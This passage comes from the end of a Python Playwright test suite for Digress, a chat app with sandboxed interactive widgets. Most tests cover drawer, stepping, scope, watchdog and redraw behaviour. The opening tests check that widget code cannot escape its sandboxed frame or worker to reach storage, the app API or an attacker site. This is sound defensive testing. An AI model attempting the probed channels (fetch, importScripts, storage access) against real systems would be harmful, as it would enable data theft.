        # ---- in depth: the engine runs in a sandboxed frame with an opaque origin and no network. What code that broke
        # out of QuickJS would find there (and in a worker started there): nothing of Digress's, and no way out.
        fr = await pg.evaluate("(()=>{const f=document.querySelector('iframe.wg-frame');return f&&[f.getAttribute('sandbox'),f.src]})()")
        check('the engine runs in a frame sandboxed without allow-same-origin', fr and fr[0] == 'allow-scripts' and fr[1].endswith('/widget-frame.html'), fr)
        frame = next(f for f in pg.frames if f.url.endswith('widget-frame.html'))
        inside = await frame.evaluate(ESCAPE_PROBE)
        check('…whose origin is opaque: no storage, no cookies, no Digress API', inside.get('origin') == 'null' and inside.get('storage') == 'blocked' and inside.get('api') == 'blocked', inside)
        # (judged by what reached the attacker site: this test's router refuses it, so a fetch fails either way)
        check('…and no way out to another site', inside.get('out') == 'blocked' and not any('from-frame' in u for u in evil), [inside, evil])
        check('…nor from a worker started there (it inherits the frame’s policy): no fetch, importScripts or IndexedDB',
              inside.get('worker') == {'api': 'blocked', 'out': 'blocked', 'imp': 'blocked', 'idb': 'blocked'} and not any('from-worker' in u or '/s.js' in u for u in evil), [inside, evil])

        check('nothing reached the attacker site, or this server from a widget’s markup', not evil, evil)
        await pg.screenshot(path=OUT + '/widgets.png')

        # ---- floating drawer: compact bottom step controls for step() widgets, chrome-free for non-step,
        # and per-conversation scope with globe upgrade/downgrade
        st = boxes.nth(3)
        await st.locator('[data-wga=float]').click()
        fw = pg.locator('#fwDrawer')
        await soon(pg, "()=>!document.querySelector('#fwDrawer')?.hidden&&!!document.querySelector('#fwStage .wg-box.wg-float.wg-step')")
        fbox = fw.locator('#fwStage .wg-box.wg-float')
        check('pinning a step() widget shows compact step controls and Reset in the floating drawer, hiding reply controls',
              await fbox.locator('.wg-bar').is_visible() and await fbox.locator('[data-wga=play]').is_visible()
              and await fbox.locator('[data-wga=prev]').is_visible() and await fbox.locator('[data-wga=prev]').is_disabled()
              and await fbox.locator('[data-wga=next]').is_visible() and await fbox.locator('[data-wga=reset]').is_visible()
              and not await fbox.locator('[data-wga=code]').is_visible() and not await fbox.locator('[data-wga=side]').is_visible())
        await fbox.locator('[id$="-mode"]').click()
        await soon(pg, "()=>document.querySelector('#fwStage [id$=\"-mode\"]')?.textContent==='mode B'")
        await fbox.locator('[data-wga=next]').click()
        await soon(pg, "()=>document.querySelector('#fwStage [id$=\"-at\"]')?.textContent==='at 1'")
        check('stepping forward in the floating drawer advances and enables Step back', not await fbox.locator('[data-wga=prev]').is_disabled())
        await fbox.locator('[data-wga=prev]').click()
        await soon(pg, "()=>document.querySelector('#fwStage [id$=\"-at\"]')?.textContent==='at 0'")
        for n in (1, 2, 3):
            await fbox.locator('[data-wga=next]').click()
            await soon(pg, f"()=>document.querySelector('#fwStage [id$=\"-at\"]')?.textContent==='at {n}'")
        await fbox.locator('[data-wga=next]').click()
        await soon(pg, "()=>document.querySelector('#fwStage [id$=\"-at\"]')?.textContent==='at 0'")
        check('wrapping forward in the floating drawer keeps step-0 settings',
              await fbox.locator('[id$="-mode"]').inner_text() == 'mode B' and await fbox.locator('[data-wga=prev]').is_disabled())
        await fbox.locator('[data-wga=reset]').click()
        await soon(pg, "()=>document.querySelector('#fwStage [id$=\"-mode\"]')?.textContent==='mode A'")
        check('Reset in the floating drawer runs init() cleanly', await fbox.locator('[id$="-at"]').inner_text() == 'at 0')

        # Scope defaults to this conversation (stored on conv.floatWidgets); globe moves between conv and localStorage
        scope = fw.locator('[data-fwa=scope]')
        scope_title_local = await scope.get_attribute('title') or ''
        check('pinned widget defaults to this conversation (saved on conv.floatWidgets), with explanatory hover tooltip',
              await scope.get_attribute('aria-pressed') == 'false' and 'this conversation' in scope_title_local.lower() and 'all conversations' in scope_title_local.lower()
              and await pg.evaluate("Object.keys(__digress.conv.floatWidgets?.items||{}).length===1")
              and await pg.evaluate("JSON.parse(localStorage.getItem('digress:floatWidgets')||'{}').items.length===1"),
              scope_title_local)
        pinned_tab_text = await fw.locator('.fw-tab.on').inner_text()
        # Pin a non-step widget too: it stays bar-free in the floating drawer
        await good.locator('[data-wga=float]').click()
        await soon(pg, "()=>!!document.querySelector('#fwStage [id$=\"-mean\"]')")
        check('non-step widget pinned to floating drawer keeps .wg-bar hidden', not await fw.locator('#fwStage .wg-bar').is_visible())
        # Switch back to the stepped tab before testing conversation switch
        await fw.locator('.fw-tab', has_text=pinned_tab_text).click()
        await soon(pg, "()=>!!document.querySelector('#fwStage [id$=\"-at\"]')")
        conv1_id = await pg.evaluate('__digress.conv.id')
        await new_conv(pg)
        await soon(pg, "()=>!document.querySelector('#fwStage [id$=\"-at\"]')")
        tabs_in_new = await fw.locator('.fw-tab[data-fwtab]').all_inner_texts()
        check('switching to another conversation hides conversation-scoped floating widgets', pinned_tab_text not in tabs_in_new, tabs_in_new)
        # Switch back to conversation 1: local widget reappears as active
        await pg.locator(f'#clist [data-conv="{conv1_id}"]').click()
        await soon(pg, "()=>!!document.querySelector('#fwStage [id$=\"-at\"]')")
        check('switching back restores the conversation-scoped widget', await fw.locator('.fw-tab.on').inner_text() == pinned_tab_text)
        # Workshop AI gets read-only conversation tools (list_branches, read_branch, search_conversation) and saves only {id,title,src}
        await pg.evaluate(r"""()=>{
          window.__origFakeLLM = window.fakeLLM;
          window.__fwToolSeen = null;
          window.fakeLLM = {
            use: async (n) => n !== 'sample' ? null : async (input, opts) => {
              if (opts && Array.isArray(opts.tools) && opts.tools.includes('list_branches')) {
                const br = await opts.callTool('list_branches', {});
                const rd = await opts.callTool('read_branch', { thread: 'main' });
                window.__fwToolSeen = { names: opts.tools, hasMain: JSON.stringify(br).includes('main'), hasMean: JSON.stringify(rd).includes('mean') };
                const src = 'function init(){return{ok:1}} function view(){return "<div id=\\"wdefs\\">defs ok</div>"}';
                const out = JSON.stringify({ title: 'Defs', explanation: 'Built from chat.', source: src });
                opts.onText && opts.onText({ text: out });
                return { text: out, truncated: false };
              }
              const fn = await window.__origFakeLLM.use(n);
              return fn(input, opts);
            }
          };
        }""")
        await fw.locator('[data-fwa=add]').click()
        await fw.locator('[data-fwa=ainew]').click()
        await pg.locator('.dg-side .diagram-editor').wait_for()
        check('workshop shows Chat access on capability', 'Chat access on' in await pg.locator('.dg-side .de-caps').inner_text())
        await pg.locator('.dg-side .diagram-editor form textarea').fill('Make a definitions cheat sheet')
        await pg.locator('.dg-side .diagram-editor form button[type=submit]').click()
        await soon(pg, "()=>!!document.querySelector('.dg-side .de-preview [id$=\"-wdefs\"]')", timeout=10000)
        tool_seen = await pg.evaluate('window.__fwToolSeen')
        check('floating-widget workshop passes and executes conversation read tools',
              bool(tool_seen and tool_seen.get('hasMain') and tool_seen.get('hasMean') and 'search_conversation' in tool_seen.get('names', [])),
              tool_seen)
        await pg.locator('.dg-side [data-do=use]').click()
        await soon(pg, "()=>!!document.querySelector('#fwStage [id$=\"-wdefs\"]')")
        saved_fw = await pg.evaluate("Object.values(__digress.conv.floatWidgets?.items||{}).find(x=>x.title==='Defs')")
        check('accepted workshop widget saves only {id,title,src} on conv.floatWidgets with no tool/chat leakage',
              saved_fw is not None and set(saved_fw.keys()) == {'id', 'title', 'src'}, saved_fw)
        await pg.evaluate("window.fakeLLM = window.__origFakeLLM; delete window.__origFakeLLM;")
        # Switch back to stepped tab and click globe to move from conv.floatWidgets to localStorage (all conversations)
        await fw.locator('.fw-tab', has_text=pinned_tab_text).click()
        await soon(pg, "()=>!!document.querySelector('#fwStage [id$=\"-at\"]')")
        await scope.click()
        await soon(pg, "()=>document.querySelector('#fwDrawer [data-fwa=scope]')?.getAttribute('aria-pressed')==='true'")
        scope_title_global = await scope.get_attribute('title') or ''
        check('clicking the globe moves the widget from conv.floatWidgets to browser-local all conversations',
              'all conversations' in scope_title_global.lower() and 'this conversation' in scope_title_global.lower()
              and await pg.evaluate("JSON.parse(localStorage.getItem('digress:floatWidgets')||'{}').items.length===2"),
              scope_title_global)
        await new_conv(pg)
        await soon(pg, "()=>document.querySelectorAll('#fwTabs .fw-tab[data-fwtab]').length>=2")
        tabs_after_upgrade = await fw.locator('.fw-tab[data-fwtab]').all_inner_texts()
        check('upgraded widget now appears in other conversations too', pinned_tab_text in tabs_after_upgrade, tabs_after_upgrade)
        # Cleanly hide floating drawer before later tests
        await fw.locator('[data-fwa=hide]').click()
        await soon(pg, "()=>!!document.querySelector('#fwRoot')?.hidden")

        # ---- the watchdog: a widget is timed from when the worker gets to it, not from when it was queued, so slow
        # starts in a row don't get a healthy one blamed; one that hangs is stopped, and the others go on from their state
        await new_conv(pg)
        await pg.evaluate("window.__digressWgLimits={open:1000,event:150}")
        ta = pg.locator('.pane[data-tid=main] textarea')
        await ta.fill('slow?'); await answered(pg, ta.press('Enter'))
        await pg.wait_for_function("[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].length===4&&[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].every(b=>!b.classList.contains('wg-wait'))", timeout=20000)
        sb = pg.locator('.pane[data-tid=main] .wg-box')
        bad_ones = await pg.evaluate("[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].map(b=>b.classList.contains('wg-bad')?b.dataset.err:'ok')")
        check('three slow starts in a row (each within its limit) all start: none is blamed for waiting its turn', bad_ones == ['ok'] * 4, bad_ones)
        await sb.nth(0).locator('button[data-click=n]').click()
        await soon(pg, "()=>/n 1/.test(document.querySelector('.pane[data-tid=main] .wg-box button[data-click=n]').textContent)", timeout=10000)
        await sb.nth(3).locator('button[data-click=go]').click()
        await pg.wait_for_function("document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].classList.contains('wg-bad')", timeout=10000)
        check('one that stops answering is stopped (the worker is ended)', 'stopped answering' in await sb.nth(3).locator('.wg-why').inner_text())
        await sb.nth(0).locator('button[data-click=n]').click()
        await soon(pg, "()=>/n 2/.test(document.querySelector('.pane[data-tid=main] .wg-box button[data-click=n]').textContent)", timeout=15000)
        check('…and the others, in a new worker, carry on from their state', True)
        await pg.evaluate("delete window.__digressWgLimits")
        await sb.nth(3).locator('[data-wga=reset]').click()
        await widgets_idle(pg)
        await sb.nth(3).locator('button[data-click=go]').click()

        # ---- assorted: patching, selects, step+tick, and state per widget, not per source
        await new_conv(pg)
        await widgets_idle(pg)
        check('widgets_idle settles cleanly after a widget is swept with a worker call in flight', True)
        ta = pg.locator('.pane[data-tid=main] textarea')
        await ta.fill('misc?'); await answered(pg, ta.press('Enter'))
        await pg.wait_for_function("[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].length===5&&[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].every(b=>!b.classList.contains('wg-wait'))", timeout=20000)
        mb = pg.locator('.pane[data-tid=main] .wg-box')
        sl = mb.nth(0).locator('input[data-input=r]')
        await sl.evaluate('e=>{e.__mine=1}'); await sl.focus()
        await pg.keyboard.press('ArrowRight')
        await soon(pg, "()=>/moved to 1/.test(document.querySelector('.pane[data-tid=main] .wg-box')?.textContent||'')")
        same = await mb.nth(0).locator('input[data-input=r]').evaluate('e=>e.__mine===1&&document.activeElement===e')
        check('a line drawn in before a slider leaves the slider (the same element, still focused) where the reader is', same)
        await pg.keyboard.press('ArrowRight')
        await soon(pg, "()=>/moved to 2/.test(document.querySelector('.pane[data-tid=main] .wg-box')?.textContent||'')")
        check('…so the next key still moves it', await mb.nth(0).locator('[id$="-n"]').inner_text() == '2')
        # Click between integer ticks and check the value that made the round trip through update().
        bounds = await sl.bounding_box()
        await sl.click(position={'x': int(bounds['width'] * 0.67), 'y': int(bounds['height'] / 2)})
        picked = await sl.input_value()
        await mb.nth(0).get_by_text('moved to ' + picked, exact=True).wait_for()
        check('a slider with no declared step picks a whole count between its endpoints',
              2 < float(picked) < 10 and float(picked).is_integer(), picked)

        st = lambda: mb.nth(1).locator('[id$="-st"]').inner_text()
        await frames(pg, 20)
        check('a widget with step() and tick() doesn’t animate before Play', (await st()).split()[1] == '0', await st())
        await mb.nth(1).locator('[data-wga=play]').click()
        await soon(pg, "()=>+document.querySelectorAll('.pane[data-tid=main] .wg-box')[1].querySelector('[id$=\"-st\"]').textContent.split(' ')[1]>3")
        await mb.nth(1).locator('[data-wga=play]').click(); await widgets_idle(pg)
        t1 = (await st()).split()[1]; await frames(pg, 20)
        check('…animates while playing, and Pause stops it', (await st()).split()[1] == t1, [t1, await st()])
        await mb.nth(2).locator('select').select_option('b')
        await widgets_idle(pg)
        check('choosing in a <select> is one event, not two', await mb.nth(2).locator('[id$="-sn"]').inner_text() == '1')
        await mb.nth(3).locator('button[data-click=n]').click(); await mb.nth(3).locator('button[data-click=n]').click()
        await soon(pg, "()=>/twin 2/.test(document.querySelectorAll('.pane[data-tid=main] .wg-box')[3].textContent)")
        await pg.evaluate('__digress.refresh()'); await frames(pg, 3)
        await pg.wait_for_function("[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].length===5&&[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].every(b=>!b.classList.contains('wg-wait'))", timeout=20000)
        tw = await pg.evaluate("[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].slice(3).map(b=>b.querySelector('button[data-click=n]').textContent)")
        check('two copies of the same widget keep their own state through a redraw', tw == ['twin 2', 'twin 0'], tw)
        await new_conv(pg)
        ta = pg.locator('.pane[data-tid=main] textarea')
        await ta.fill('twin again?'); await answered(pg, ta.press('Enter'))
        await pg.wait_for_function("(()=>{const b=document.querySelector('.pane[data-tid=main] .wg-box');return b&&!b.classList.contains('wg-wait')})()", timeout=20000)
        check('…and the same widget in another conversation starts fresh', await pg.locator('.pane[data-tid=main] .wg-box button[data-click=n]').inner_text() == 'twin 0')

        # ---- layout(): a graph laid out in the sandbox (dagre), drawn by the widget
        await new_conv(pg)
        ta = pg.locator('.pane[data-tid=main] textarea')
        await ta.fill('graph?'); await answered(pg, ta.press('Enter'))
        await pg.wait_for_function("(()=>{const b=document.querySelector('.pane[data-tid=main] .wg-box');return b&&!b.classList.contains('wg-wait')})()", timeout=20000)
        gb = pg.locator('.pane[data-tid=main] .wg-box')
        err = await gb.evaluate("b=>b.dataset.err||''")
        boxes_ = await pg.evaluate("[...document.querySelectorAll('.pane[data-tid=main] .wg-box rect[data-click]')].map(r=>['x','y','width','height'].map(k=>+r.getAttribute(k)))")
        overlap = [(i, j) for i in range(len(boxes_)) for j in range(i + 1, len(boxes_)) if boxes_[i][0] < boxes_[j][0] + boxes_[j][2] and boxes_[j][0] < boxes_[i][0] + boxes_[i][2] and boxes_[i][1] < boxes_[j][1] + boxes_[j][3] and boxes_[j][1] < boxes_[i][1] + boxes_[i][3]]
        check('layout() places every node, none overlapping', not err and len(boxes_) == 5 and not overlap, [err, boxes_, overlap])
        paths = await pg.evaluate("[...document.querySelectorAll('.pane[data-tid=main] .wg-box .wg-stage path')].map(p=>p.getAttribute('d'))")
        check('…and gives each edge a path to draw', len(paths) == 5 and all(p and p.startswith('M') for p in paths), paths)
        await gb.locator('rect[data-click=c]').click()
        await soon(pg, "()=>document.querySelector('.pane[data-tid=main] .wg-box [id$=\"-sel\"]').textContent==='c'")
        again = await pg.evaluate("[...document.querySelectorAll('.pane[data-tid=main] .wg-box rect[data-click]')].map(r=>['x','y','width','height'].map(k=>+r.getAttribute(k)))")
        check('…the same layout on the next redraw (a copy each time, cached)', again == boxes_, [boxes_, again])

        # ---- a state too big to keep starts over on a redraw (it used to go back to the last one small enough); and a
        # redraw that reorders thousands of keyed parts stays fast (matching them by scanning was quadratic)
        await new_conv(pg)
        ta = pg.locator('.pane[data-tid=main] textarea')
        await ta.fill('grow?'); await answered(pg, ta.press('Enter'))
        await pg.wait_for_function("[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].length===2&&[...document.querySelectorAll('.pane[data-tid=main] .wg-box')].every(b=>!b.classList.contains('wg-wait'))", timeout=20000)
        gw = pg.locator('.pane[data-tid=main] .wg-box').nth(0)
        for n in (1, 2):
            await gw.locator('button[data-click=n]').click()
            await soon(pg, f"()=>/grow {n}/.test(document.querySelector('.pane[data-tid=main] .wg-box button[data-click=n]').textContent)")
        gid = await pg.evaluate('__digress.conv.id')
        await new_conv(pg); await pg.evaluate("id=>{location.hash='#c='+id}", gid)   # away and back: its panes drawn again from scratch
        await pg.wait_for_function("id=>__digress.conv.id===id", arg=gid, timeout=20000)
        await pg.wait_for_function("(()=>{const b=document.querySelector('.pane[data-tid=main] .wg-box');return b&&!b.classList.contains('wg-wait')&&b.querySelector('button[data-click=n]')})()", timeout=20000)
        gtxt = await pg.locator('.pane[data-tid=main] .wg-box').nth(0).locator('button[data-click=n]').inner_text()
        check('a state too big to keep starts over when redrawn, not from an older one', gtxt == 'grow 0', gtxt)
        mw = pg.locator('.pane[data-tid=main] .wg-box').nth(1)
        await pg.evaluate("window.__lt=0;new PerformanceObserver(l=>{for(const e of l.getEntries())window.__lt=Math.max(window.__lt,e.duration)}).observe({type:'longtask'})")
        await mw.locator('[data-click=k0]').dispatch_event('click')
        await soon(pg, "()=>/reversed/.test(document.querySelectorAll('.pane[data-tid=main] .wg-box')[1].querySelector('[id$=\"-st\"]').textContent)", timeout=20000)
        first = await mw.locator('.wg-stage span').first.inner_text()
        longest = await pg.evaluate('window.__lt')
        check('reversing 4,000 keyed parts redraws in order, without freezing the page (longest task under 400 ms)', first.strip() == '3999' and longest < 400, [first, longest])
        check('no page errors', not errs, errs[:3])
        await b.close()
    print('\nall passed' if not fails else f'\n{len(fails)} failed: {fails}')
    sys.exit(1 if fails else 0)

asyncio.run(main())
